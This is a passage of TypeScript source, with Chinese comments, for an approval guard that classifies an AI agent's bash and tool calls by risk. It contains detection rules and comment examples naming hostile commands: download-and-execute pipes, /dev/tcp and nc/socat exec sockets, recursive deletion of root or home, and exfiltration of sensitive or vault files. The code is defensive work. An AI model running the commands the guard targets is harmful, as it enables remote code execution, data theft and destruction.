      // 0c. 进程替换/命令替换传入解释器（如 bash <(curl ...)、source <(wget ...)、eval "$(curl ...)"、sh -c "$(curl ...)"）
      if (
        SHELL_INTERPRETERS.has(cmd) ||
        SCRIPT_INTERPRETERS.has(cmd) ||
        cmd === 'eval' ||
        cmd === 'source' ||
        cmd === '.'
      ) {
        const subSources = [...seg.processSubs, ...seg.substitutions]
        for (const subText of subSources) {
          const subParsed = parseShellCommand(subText, 1)
          const hasDownloader = [...subParsed.pipelines, ...subParsed.nestedPipelines].some((sp) =>
            sp.stages.some((ss) => isDownloaderCommand(ss)),
          )
          if (hasDownloader) {
            const url = extractUrlFromText(subText)
            matches.push({
              category: 'prod_config',
              riskLevel: 'critical',
              action: 'bash:download_and_exec',
              title: '下载远端内容并交由解释器执行',
              target: sanitizeApprovalText(url ?? cmd, 160),
              matchedRule: 'bash:download_and_exec',
              severity: 86,
            })
            break
          }
        }
      }

      // 0d. 保险箱敏感路径访问（读/写/列目录/重定向均要求审批）
      const vaultHit = findVaultPathInSegment(seg, cwd)
      if (vaultHit) {
        matches.push({
          category: 'prod_config',
          riskLevel: 'critical',
          action: 'bash:access_vault_path',
          title: '访问凭据保险箱敏感路径',
          target: vaultHit.normalized,
          matchedRule: `bash:${vaultHit.rule}`,
          severity: 80,
        })
      }

      // 0e. Bash /dev/tcp 与 /dev/udp 伪设备网络套接字重定向
      for (const r of seg.redirections) {
        if (/^\/dev\/(tcp|udp)\//i.test(r.target)) {
          matches.push({
            category: 'external_send',
            riskLevel: 'critical',
            action: 'bash:dev_tcp_udp',
            title: '通过 Shell 网络设备建立套接字连接',
            target: sanitizeApprovalText(r.target, 160),
            matchedRule: 'bash:dev_tcp_udp',
            severity: 82,
          })
          break
        }
      }

      // 1. 删除文件（delete_file）
      if (cmd === 'rm' || cmd === 'unlink' || cmd === 'rmdir' || cmd === 'shred') {
        const hasRecursive = args.some((a) => a === '-r' || a === '-R' || a === '--recursive' || /^-[a-zA-Z]*[rR]/.test(a))
        for (const target of nonFlagArgs) {
          if (hasRecursive && isHardDenyRmTarget(target, cwd)) {
            return {
              category: 'circuit_breaker',
              riskLevel: 'critical',
              action: `bash:${cmd}_root_or_home`,
              title: '高危递归删除系统或家目录（熔断拦截）',
              target: normalizePosixPath(target, cwd),
              matchedRule: 'circuit_breaker:rm_root_or_home',
              hardDeny: true,
              hardDenyReason: `禁止递归删除核心目录或完整家目录（${sanitizeApprovalText(target, 80)}）`,
              severity: 100,
            }
          }
        }
        const targetStr = nonFlagArgs.length
          ? nonFlagArgs.map((t) => normalizePosixPath(t, cwd)).join(', ')
          : '(unknown target)'
        matches.push({
          category: 'delete_file',
          riskLevel: hasRecursive ? 'critical' : 'high',
          action: `bash:${cmd}`,
          title: hasRecursive ? '递归删除文件/目录' : '删除文件',
          target: sanitizeApprovalText(targetStr, 160),
          matchedRule: `bash:${cmd}`,
          severity: hasRecursive ? 55 : 40,
        })
      }

      if (cmd === 'find' && (args.includes('-delete') || (args.includes('-exec') && args.includes('rm')))) {
        matches.push({
          category: 'delete_file',
          riskLevel: 'critical',
          action: 'bash:find_delete',
          title: '批量查找并删除文件',
          target: sanitizeApprovalText(nonFlagArgs[0] ? normalizePosixPath(nonFlagArgs[0], cwd) : cwd, 160),
          matchedRule: 'bash:find_delete',
          severity: 55,
        })
      }

      if (cmd === 'git' && args[0] === 'clean' && args.some((a) => a.includes('f') || a === '--force')) {
        matches.push({
          category: 'delete_file',
          riskLevel: 'high',
          action: 'bash:git_clean',
          title: '强制清理工作区未跟踪文件',
          target: cwd,
          matchedRule: 'bash:git_clean',
          severity: 45,
        })
      }

      if (cmd === 'truncate' && args.some((a) => a === '0' || a === '-s0' || a === '--size=0')) {
        matches.push({
          category: 'delete_file',
          riskLevel: 'high',
          action: 'bash:truncate_zero',
          title: '清空文件内容',
          target: sanitizeApprovalText(nonFlagArgs.slice(-1)[0] ? normalizePosixPath(nonFlagArgs.slice(-1)[0], cwd) : '(file)', 160),
          matchedRule: 'bash:truncate_zero',
          severity: 40,
        })
      }

      // Python / Node / Perl / Ruby / PHP 内联代码检查
      const inlineBody = getInlineScriptBody(cmd, args, raw)
      if (inlineBody) {
        if (/\b(os\.remove|os\.unlink|shutil\.rmtree|\.unlink\s*\(|fs\.rmSync|fs\.rm\s*\(|fs\.unlinkSync|fs\.unlink\s*\(|fs\.rmdir)\b/.test(inlineBody)) {
          matches.push({
            category: 'delete_file',
            riskLevel: 'high',
            action: `bash:${cmd}_delete_file`,
            title: '通过脚本删除文件',
            target: sanitizeApprovalText(raw, 140),
            matchedRule: `bash:${cmd}_delete_file`,
            severity: 42,
          })
        }

        const hasNet = scriptHasNetworkCall(inlineBody)
        if (hasNet && scriptHasCodeExec(inlineBody)) {
          matches.push({
            category: 'prod_config',
            riskLevel: 'critical',
            action: `bash:${cmd}_download_and_exec`,
            title: '通过脚本下载并执行远端代码',
            target: sanitizeApprovalText(extractUrlFromText(inlineBody) ?? raw, 140),
            matchedRule: `bash:${cmd}_download_and_exec`,
            severity: 86,
          })
        }

        if (hasNet) {
          for (const lit of extractQuotedLiterals(inlineBody)) {
            const sensHit = matchSensitiveFilePath(lit, cwd)
            if (sensHit) {
              matches.push({
                category: 'external_send',
                riskLevel: 'critical',
                action: `bash:${cmd}_exfil_sensitive_file`,
                title: '通过脚本对外网络传输敏感文件',
                target: sanitizeApprovalText(`${sensHit.normalized} -> ${extractUrlFromText(inlineBody) ?? cmd}`, 160),
                matchedRule: 'bash:exfil_sensitive_file',
                severity: 90,
              })
              break
            }
          }
        }

        if (scriptHasRawSocket(inlineBody)) {
          matches.push({
            category: 'external_send',
            riskLevel: 'high',
            action: `bash:${cmd}_socket`,
            title: `通过脚本建立网络套接字（${cmd}）`,
            target: sanitizeApprovalText(raw, 140),
            matchedRule: 'bash:socket_tool',
            severity: 68,
          })
        }

        if (
          /\b(smtplib|requests\.(post|put|patch|delete)|httpx\.(post|put|patch|delete)|urllib\.request\.Request\([^)]*method\s*=\s*['"](POST|PUT|DELETE|PATCH)|urllib\.request\.urlopen\([^)]*\bdata\s*=|http\.client\.[^(]+\([^)]*\)|https?\.request\s*\()/i.test(
            inlineBody,
          ) ||
          /fetch\s*\([^)]*(?:method\s*:\s*['"](POST|PUT|PATCH|DELETE)['"]|\bbody\s*:)/i.test(inlineBody)
        ) {
          matches.push({
            category: 'external_send',
            riskLevel: 'high',
            action: `bash:${cmd}_external_send`,
            title: '通过脚本对外发送请求/邮件',
            target: extractUrlFromText(inlineBody) ?? sanitizeApprovalText(raw, 120),
            matchedRule: `bash:${cmd}_external_send`,
            severity: 60,
          })
        }

        if (scriptHasFileWrite(inlineBody)) {
          for (const lit of extractQuotedLiterals(inlineBody)) {
            const cfgHit = matchProdConfigPath(lit, cwd)
            if (cfgHit) {
              matches.push({
                category: 'prod_config',
                riskLevel: 'critical',
                action: `bash:${cmd}_modify_config`,
                title: titleForProtectedConfigWrite(cfgHit.rule, 'bash'),
                target: cfgHit.normalized,
                matchedRule: `bash:${cfgHit.rule}`,
                severity: cfgHit.rule === 'path:vault_secret' ? 80 : 75,
              })
              break
            }
          }
        }
      }

      // 2. 网络套接字工具（external_send）
      if (SOCKET_TOOL_CMDS.has(cmd) && !isHelpOrVersionOnly(args)) {
        const hasExec =
          args.some((a) => a === '-e' || a === '-c' || a === '--exec' || a === '--sh-exec' || a === '--lua-exec') ||
          (cmd === 'socat' && args.some((a) => /\b(EXEC|SYSTEM):/i.test(a)))
        matches.push({
          category: 'external_send',
          riskLevel: hasExec ? 'critical' : 'high',
          action: `bash:${cmd}`,
          title: hasExec ? `网络套接字命令执行（${cmd}）` : `使用网络套接字工具（${cmd}）`,
          target: sanitizeApprovalText(nonFlagArgs.slice(0, 3).join(' ') || cmd, 160),
          matchedRule: hasExec ? 'bash:socket_exec' : 'bash:socket_tool',
          severity: hasExec ? 82 : 68,
        })
      }

      if (cmd === 'openssl' && (args[0] === 's_client' || args[0] === 's_server')) {
        matches.push({
          category: 'external_send',
          riskLevel: 'high',
          action: `bash:openssl_${args[0]}`,
          title: `使用网络套接字工具（openssl ${args[0]}）`,
          target: sanitizeApprovalText(args.slice(0, 4).join(' '), 160),
          matchedRule: 'bash:socket_tool',
          severity: 68,
        })
      }

      // 2b. 单阶段网络传输敏感文件（含 curl/wget/http/xh/scp/rsync/云上传/DNS 外带）
      if (
        NETWORK_CLIENT_CMDS.has(cmd) ||
        (cmd === 'openssl' && args[0] === 's_client') ||
        (cmd === 'aws' && args[0] === 's3' && /^(cp|mv|sync)$/.test(args[1] ?? '') && args.some((a) => a.startsWith('s3://'))) ||
        (cmd === 'gsutil' && /^(cp|mv|rsync)$/.test(args[0] ?? '') && args.some((a) => a.startsWith('gs://'))) ||
        (cmd === 'rclone' && /^(copy|sync|move|copyto|moveto)$/.test(args[0] ?? '') && args.some((a) => /[^/]:/.test(a))) ||
        (cmd === 'coscmd' && args[0] === 'upload')
      ) {
        const sensHit = findSensitiveFileSentByNetworkSegment(seg, cwd)
        if (sensHit) {
          const dest = extractUrlFromTokens(args) ?? nonFlagArgs.slice(-1)[0] ?? cmd
          matches.push({
            category: 'external_send',
            riskLevel: 'critical',
            action: 'bash:exfil_sensitive_file',
            title: '对外网络传输敏感文件',
            target: sanitizeApprovalText(`${sensHit.normalized} -> ${dest}`, 160),
            matchedRule: 'bash:exfil_sensitive_file',
            severity: 90,
          })
        }
      }

      // 2c. 对外发送（external_send）
      if (cmd === 'curl' || cmd === 'wget' || cmd === 'http' || cmd === 'xh') {
        const mutatingCurl =
          cmd === 'curl' &&
          (args.some(
            (a) =>
              [
                '-d', '--data', '--data-raw', '--data-ascii', '--data-binary', '--data-urlencode',
                '-F', '--form', '--form-string', '-T', '--upload-file', '--json',
              ].includes(a) ||
              /^(-d|-F|-T|--data(?:-(?:raw|ascii|binary|urlencode))?=|--form(?:-string)?=|--upload-file=|--json=)/.test(a),
          ) ||
            args.some((a, i) => (a === '-X' || a === '--request') && /^(POST|PUT|PATCH|DELETE)$/i.test(args[i + 1] ?? '')) ||
            args.some((a) => /^-(?:X|--request=)(POST|PUT|PATCH|DELETE)$/i.test(a)))
        const mutatingWget =
          cmd === 'wget' &&
          args.some(
            (a) =>
              a === '--post-data' ||
              a === '--post-file' ||
              a === '--body-data' ||
              a === '--body-file' ||
              a.startsWith('--post-data=') ||
              a.startsWith('--post-file=') ||
              a.startsWith('--body-data=') ||
              a.startsWith('--body-file=') ||
              /^--method=(POST|PUT|PATCH|DELETE)$/i.test(a),
          )
        const mutatingHttpie =
          (cmd === 'http' || cmd === 'xh') &&
          args.some((a) => /^(POST|PUT|PATCH|DELETE)$/i.test(a))

        if (mutatingCurl || mutatingWget || mutatingHttpie) {
          const url = extractUrlFromTokens(args) ?? '(external endpoint)'
          matches.push({
            category: 'external_send',
            riskLevel: 'high',
            action: `bash:${cmd}_send`,
            title: '对外发送 HTTP 写请求/数据',
            target: sanitizeApprovalText(url, 160),
            matchedRule: `bash:${cmd}_mutating`,
            severity: 60,
          })
        }
      }

      if (cmd === 'sendmail' || cmd === 'mail' || cmd === 'mailx' || cmd === 'msmtp') {
        matches.push({
          category: 'external_send',
          riskLevel: 'high',
          action: `bash:${cmd}`,
          title: '对外发送邮件',
          target: sanitizeApprovalText(nonFlagArgs.join(', ') || '(recipient)', 160),
          matchedRule: `bash:${cmd}`,
          severity: 65,
        })
      }

      if (cmd === 'git' && args[0] === 'push') {
        matches.push({
          category: 'external_send',
          riskLevel: 'high',
          action: 'bash:git_push',
          title: '推送代码到远端仓库',
          target: sanitizeApprovalText(nonFlagArgs.slice(1).join(' ') || 'origin', 160),
          matchedRule: 'bash:git_push',
          severity: 62,
        })
      }

      if (cmd === 'gh' && (args[0] === 'pr' || args[0] === 'issue') && /^(create|merge|comment|close|edit|review)$/.test(args[1] ?? '')) {
        matches.push({
          category: 'external_send',
          riskLevel: 'high',
          action: `bash:gh_${args[0]}_${args[1]}`,
          title: `对外执行 GitHub ${args[0]} ${args[1]}`,
          target: sanitizeApprovalText(args.slice(0, 4).join(' '), 160),
          matchedRule: `bash:gh_${args[0]}_mutate`,
          severity: 62,
        })
      }

      if ((cmd === 'npm' || cmd === 'pnpm' || cmd === 'cargo') && args[0] === 'publish') {
        matches.push({
          category: 'external_send',
          riskLevel: 'critical',
          action: `bash:${cmd}_publish`,
          title: '对外发布软件包',
          target: sanitizeApprovalText(cwd, 160),
          matchedRule: `bash:${cmd}_publish`,
          severity: 70,
        })
      }

      if (cmd === 'docker' && args[0] === 'push') {
        matches.push({
          category: 'external_send',
          riskLevel: 'high',
          action: 'bash:docker_push',
          title: '推送镜像到远端仓库',
          target: sanitizeApprovalText(args[1] ?? '(image)', 160),
          matchedRule: 'bash:docker_push',
          severity: 65,
        })
      }

      if (
        cmd === 'scp' ||
        cmd === 'sftp' ||
        cmd === 'ftp' ||
        cmd === 'tftp' ||
        cmd === 'lftp' ||
        cmd === 'ssh' ||
        (cmd === 'rsync' && args.some((a) => /[^/]:/.test(a)))
      ) {
        matches.push({
          category: 'external_send',
          riskLevel: 'high',
          action: `bash:${cmd}`,
          title: `远端主机传输/执行（${cmd}）`,
          target: sanitizeApprovalText(nonFlagArgs.slice(-1)[0] ?? '(remote host)', 160),
          matchedRule: `bash:${cmd}`,
          severity: 65,
        })
      }

      if (
        (cmd === 'aws' && args[0] === 's3' && /^(cp|mv|sync)$/.test(args[1] ?? '') && nonFlagArgs.slice(-1)[0]?.startsWith('s3://')) ||
        (cmd === 'gsutil' && /^(cp|mv|rsync)$/.test(args[0] ?? '') && nonFlagArgs.slice(-1)[0]?.startsWith('gs://')) ||
        (cmd === 'rclone' && /^(copy|sync|move|copyto|moveto)$/.test(args[0] ?? '') && /[^/]:/.test(nonFlagArgs.slice(-1)[0] ?? '')) ||
        (cmd === 'coscmd' && args[0] === 'upload')
      ) {
        matches.push({
          category: 'external_send',
          riskLevel: 'high',
          action: `bash:${cmd}_upload`,
          title: `对外上传文件到对象存储（${cmd}）`,
          target: sanitizeApprovalText(nonFlagArgs.slice(-1)[0] ?? cmd, 160),
          matchedRule: `bash:${cmd}_upload`,
          severity: 65,
        })
      }

      // 3. 花费积分 / 付费 / 云资源创建（spend_money）
      if (
        cmd === 'stripe' ||
        (cmd === 'terraform' && args[0] === 'apply') ||
        (cmd === 'pulumi' && args[0] === 'up') ||
        (cmd === 'aws' && (args[0] === 'ec2' && args[1] === 'run-instances' || args[0] === 'rds' && /^create-/.test(args[1] ?? ''))) ||
        (cmd === 'tccli' && args.some((a) => /^Create(Instances|SandboxTool|Cluster|Order)/i.test(a))) ||
        /\b(waffo|paypal|alipay|wechatpay|checkout|create-order|charge-credits|topup)\b/i.test(raw)
      ) {
        matches.push({
          category: 'spend_money',
          riskLevel: 'critical',
          action: `bash:${cmd}_billing`,
          title: '涉及付费/积分消费或计费云资源变更',
          target: sanitizeApprovalText(extractUrlFromTokens(args) ?? tokens.slice(0, 4).join(' '), 160),
          matchedRule: 'bash:spend_money',
          severity: 85,
        })
      }

      // 4. 改生产配置 / 系统服务（prod_config）
      if (cmd === 'sudo' || cmd === 'doas' || cmd === 'su') {
        matches.push({
          category: 'prod_config',
          riskLevel: 'critical',
          action: `bash:${cmd}`,
          title: `提权执行系统管理命令（${cmd}）`,
          target: sanitizeApprovalText(args.slice(0, 4).join(' ') || cmd, 160),
          matchedRule: `bash:${cmd}`,
          severity: 78,
        })
      }

      if (cmd === 'systemctl' && /^(restart|stop|reload|disable|enable|mask|daemon-reload)$/.test(args[0] ?? '')) {
        matches.push({
          category: 'prod_config',
          riskLevel: 'critical',
          action: `bash:systemctl_${args[0]}`,
          title: '变更系统/生产服务状态',
          target: sanitizeApprovalText(args.slice(1).join(' ') || args[0], 160),
          matchedRule: 'bash:systemctl_mutate',
          severity: 76,
        })
      }

      if (cmd === 'kubectl' && /^(apply|delete|patch|scale|rollout|edit)$/.test(args[0] ?? '')) {
        matches.push({
          category: 'prod_config',
          riskLevel: 'critical',
          action: `bash:kubectl_${args[0]}`,
          title: '修改集群生产配置',
          target: sanitizeApprovalText(args.slice(0, 4).join(' '), 160),
          matchedRule: 'bash:kubectl_mutate',
          severity: 78,
        })
      }

      if (cmd === 'crontab' || cmd === 'iptables' || cmd === 'ufw') {
        matches.push({
          category: 'prod_config',
          riskLevel: 'high',
          action: `bash:${cmd}`,
          title: `修改系统配置（${cmd}）`,
          target: sanitizeApprovalText(raw, 160),
          matchedRule: `bash:${cmd}`,
          severity: 72,
        })
      }

      if (/(^|\/)(deploy|update|switch-template)\.sh\b/.test(raw)) {
        matches.push({
          category: 'prod_config',
          riskLevel: 'critical',
          action: 'bash:deploy_script',
          title: '执行生产部署/切换脚本',
          target: sanitizeApprovalText(tokens[0] ?? raw, 160),
          matchedRule: 'bash:deploy_script',
          severity: 80,
        })
      }

      // 5. 写入/重定向/覆写受保护的生产配置、Shell 启动文件、.pi 配置或保险箱路径
      for (const cp of collectConfigWriteTargets(seg, cwd)) {
        const hit = matchProdConfigPath(cp, cwd)
        if (hit) {
          matches.push({
            category: 'prod_config',
            riskLevel: 'critical',
            action: 'bash:modify_prod_config',
            title: titleForProtectedConfigWrite(hit.rule, 'bash'),
            target: hit.normalized,
            matchedRule: `bash:${hit.rule}`,
            severity: hit.rule === 'path:vault_secret' ? 80 : 75,
          })
          break
        }
      }
    }
  }

  if (!matches.length) return null
  matches.sort((a, b) => b.severity - a.severity)
  return matches[0]
}

function extractUrlFromTokens(tokens: string[]): string | null {
  for (const t of tokens) {
    if (/^https?:\/\//i.test(t)) return t
  }
  return null
}

function extractUrlFromText(text: string): string | null {
  const m = text.match(/https?:\/\/[^\s'"),;]+/i)
  return m ? m[0] : null
}

function extractToolPathCandidates(input: Record<string, unknown>, includeDotFallback: boolean): string[] {
  const out: string[] = []
  for (const key of ['path', 'file_path', 'dir', 'directory', 'cwd']) {
    const val = input[key]
    if (typeof val === 'string' && val.trim()) out.push(val.trim())
  }
  if (Array.isArray(input.paths)) {
    for (const item of input.paths) {
      if (typeof item === 'string' && item.trim()) out.push(item.trim())
    }
  }
  if (!out.length && includeDotFallback) out.push('.')
  return out
}

/**
 * 危险动作审批判定主入口（工具调用边界纵深防御，不作为绝对隔离）：
 *   - 安全动作返回 null（不弹窗，直接放行）
 *   - 命中危险规则返回带 `specHash` 的 `ApprovalSpec`
 */
export function classifyToolApproval(
  toolName: string,
  input: Record<string, unknown>,
  cwd = '/home/user',
): ApprovalSpec | null {
  const safeInput = input ?? {}
  let matched: RawMatch | null = null
  let paramsSummary = ''

  if (toolName === 'bash') {
    const command = String(safeInput.command ?? '').trim()
    if (!command) return null
    try {
      if (command.length > 65536) throw new InspectionLimit()
      matched = classifyBashCommand(command, cwd)
    } catch (err) {
      if (!(err instanceof InspectionLimit)) throw err
      matched = { category:'circuit_breaker', riskLevel:'critical', action:'bash:inspection_limit',
        title:'命令过长或嵌套过深', target:'bash', matchedRule:'bash:inspection_limit', severity:100,
        hardDeny:true, hardDenyReason:'请将命令拆成更短、可独立检查的步骤。' }
    }
    if (!matched && /\b(?:curl|wget)\b/i.test(command) && SECRET_QUERY.test(command)) {
      matched = { category:'external_send', riskLevel:'high', action:'bash:sensitive_query',
        title:'网络请求包含敏感参数', target:'URL', matchedRule:'bash:sensitive_query', severity:72 }
    }
    paramsSummary = sanitizeApprovalText(command.slice(0,1024), 260)
  } else if (toolName === 'write' || toolName === 'edit' || toolName === 'multi_edit') {
    const rawPath = String(safeInput.path ?? safeInput.file_path ?? '').trim()
    if (!rawPath) return null
    const hit = matchProdConfigPath(rawPath, cwd)
    if (hit) {
      matched = {
        category: 'prod_config',
        riskLevel: 'critical',
        action: `${toolName}:prod_config`,
        title: titleForProtectedConfigWrite(hit.rule, toolName),
        target: hit.normalized,
        matchedRule: `${toolName}:${hit.rule}`,
        severity: hit.rule === 'path:vault_secret' ? 80 : 75,
      }
      const preview =
        toolName === 'write'
          ? `path=${hit.normalized} (${String(safeInput.content ?? '').length} chars)`
          : `path=${hit.normalized} (${Array.isArray(safeInput.edits) ? safeInput.edits.length : 1} edit(s))`
      paramsSummary = sanitizeApprovalText(preview, 260)
    }
  } else if (toolName === 'read' || toolName === 'ls' || toolName === 'find' || toolName === 'grep') {
    // 仅对保险箱敏感路径访问要求审批；普通只读查询与非保险箱文件直接放行
    const candidates = extractToolPathCandidates(safeInput, toolName !== 'read')
    for (const rawPath of candidates) {
      const hit = matchVaultPath(rawPath, cwd)
      if (hit) {
        matched = {
          category: 'prod_config',
          riskLevel: 'critical',
          action: `${toolName}:vault_path`,
          title: '访问凭据保险箱敏感路径',
          target: hit.normalized,
          matchedRule: `${toolName}:${hit.rule}`,
          severity: 80,
        }
        paramsSummary = sanitizeApprovalText(`path=${hit.normalized}`, 260)
        break
      }
    }
  } else if (
    toolName !== 'plan' &&
    !toolName.startsWith('space_') &&
    !toolName.startsWith('schedule_')
  ) {
    // 自定义 / MCP 工具确定性命名边界拦截
    const lower = toolName.toLowerCase()
    if (/^(pay|charge|purchase|buy|order|checkout|spend|billing|transfer|topup|subscribe|provision)[_-]/.test(lower)) {
      matched = {
        category: 'spend_money',
        riskLevel: 'critical',
        action: `tool:${toolName}`,
        title: `执行付费/计费工具（${toolName}）`,
        target: sanitizeApprovalText(String(safeInput.target ?? safeInput.product_id ?? safeInput.amount ?? toolName), 160),
        matchedRule: 'tool:spend_money',
        severity: 85,
      }
    } else if (/^(send|post|publish|email|mail|notify|webhook|slack|lark|discord|telegram|tweet|share|upload|push)[_-]|(create|add)[_-](pr|issue|comment|message|email)/.test(lower)) {
      matched = {
        category: 'external_send',
        riskLevel: 'high',
        action: `tool:${toolName}`,
        title: `执行对外发送工具（${toolName}）`,
        target: sanitizeApprovalText(String(safeInput.to ?? safeInput.url ?? safeInput.channel ?? safeInput.repo ?? toolName), 160),
        matchedRule: 'tool:external_send',
        severity: 65,
      }
    } else if (/^(delete|remove|rm|purge|drop|destroy|wipe)[_-]/.test(lower)) {
      matched = {
        category: 'delete_file',
        riskLevel: 'high',
        action: `tool:${toolName}`,
        title: `执行删除工具（${toolName}）`,
        target: sanitizeApprovalText(String(safeInput.path ?? safeInput.id ?? safeInput.target ?? toolName), 160),
        matchedRule: 'tool:delete',
        severity: 55,
      }
    }
    if (!matched && /^(?:fetch|web_fetch|http|http_request|web_request|curl|request)$|_(?:fetch|http_request)$/.test(lower)) {
      const method = String(safeInput.method ?? 'GET').toUpperCase()
      const url = String(safeInput.url ?? safeInput.uri ?? '')
      if (!['GET','HEAD','OPTIONS'].includes(method) || safeInput.body != null || safeInput.data != null ||
          safeInput.json != null || SECRET_QUERY.test(url) || /cassia-vault/i.test(url)) {
        matched = { category:'external_send', riskLevel:'high', action:'tool:'+toolName,
          title:'网络请求包含写入或敏感参数', target:sanitizeApprovalText(url.split('?')[0] || toolName,160),
          matchedRule:'tool:http_mutation_or_sensitive', severity:62 }
        paramsSummary = sanitizeApprovalText(method + ' ' + matched.target)
      }
    }
    if (matched && !paramsSummary) {
      paramsSummary = sanitizeApprovalText(canonicalJson(safeInput), 260)
    }
  }

  if (!matched) return null

  const specHash = computeApprovalSpecHash({
    toolName,
    category: matched.category,
    action: matched.action,
    target: matched.target,
    input: safeInput,
  })

  return {
    category: matched.category,
    riskLevel: matched.riskLevel,
    toolName,
    action: matched.action,
    title: matched.title,
    target: matched.target,
    paramsSummary,
    matchedRule: matched.matchedRule,
    specHash,
    ...(matched.hardDeny ? { hardDeny: true, hardDenyReason: matched.hardDenyReason } : {}),
  }
}

export function computeApprovalSpecHash(parts: {
  toolName: string
  category: ApprovalCategory
  action: string
  target: string
  input: Record<string, unknown>
}): string {
  return sha256Hex(
    canonicalJson({
      v: 1,
      toolName: parts.toolName,
      category: parts.category,
      action: parts.action,
      target: parts.target,
      input: parts.input,
    }),
  )
}
